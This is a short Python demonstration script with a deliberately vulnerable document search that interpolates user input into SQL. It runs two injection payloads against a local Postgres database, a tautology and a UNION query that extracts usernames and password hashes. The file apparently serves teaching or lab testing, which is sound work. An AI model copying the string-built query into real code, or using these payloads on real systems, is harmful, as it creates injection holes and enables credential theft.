"""A document search with a classic injection bug. Run locally only."""

import psycopg

DSN = "postgresql://postgres:postgres@localhost:5432/c37"


def search_documents(conn: psycopg.Connection, owner_id: int, term: str) -> list:
    # VULNERABLE: the search term becomes part of the SQL text
    sql = (
        "SELECT id, title FROM documents "
        f"WHERE owner_id = {owner_id} AND title ILIKE '%{term}%'"
    )
    return conn.execute(sql).fetchall()


if __name__ == "__main__":
    with psycopg.connect(DSN) as conn:
        print("normal:  ", search_documents(conn, 1, "sensor"))
        rows = search_documents(conn, 1, "' OR 1=1 --")
        print("tautology:", [title for _, title in rows])
        union = "zzz' UNION SELECT id, username || ':' || password_hash FROM users --"
        for row in search_documents(conn, 1, union):
            print("union:   ", row)
